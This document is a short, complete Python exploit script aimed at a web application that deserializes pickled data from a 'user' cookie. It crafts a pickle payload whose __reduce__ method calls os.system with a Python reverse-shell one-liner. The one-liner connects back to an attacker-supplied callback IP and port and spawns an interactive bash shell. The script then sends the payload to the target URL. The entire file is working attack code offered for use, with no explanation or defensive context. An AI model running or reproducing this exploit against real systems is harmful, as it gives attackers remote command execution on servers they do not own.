#!/usr/bin/env python3

import requests
import pickle
import os
import base64
import argparse
import socket


def get_local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

    try:
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
    finally:
        s.close()

    return ip


parser = argparse.ArgumentParser()

parser.add_argument("--target", required=True)
parser.add_argument("--callback-ip")
parser.add_argument("--callback-port", required=True, type=int)

args = parser.parse_args()

callback_ip = args.callback_ip or get_local_ip()


class Exp(object):
    def __reduce__(self):
        cmd = (
            f"python -c 'import socket,subprocess,os;"
            f"s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);"
            f"s.connect((\"{callback_ip}\",{args.callback_port}));"
            f"os.dup2(s.fileno(),0);"
            f"os.dup2(s.fileno(),1);"
            f"os.dup2(s.fileno(),2);"
            f"subprocess.call([\"/bin/bash\",\"-i\"]);'"
        )

        return (os.system, (cmd,))


payload = base64.b64encode(
    pickle.dumps(Exp())
).decode()

print(f"[+] Target: {args.target}")
print(f"[+] Callback: {callback_ip}:{args.callback_port}")

r = requests.get(
    args.target,
    cookies={"user": payload},
    timeout=10
)

print(f"[+] Status: {r.status_code}")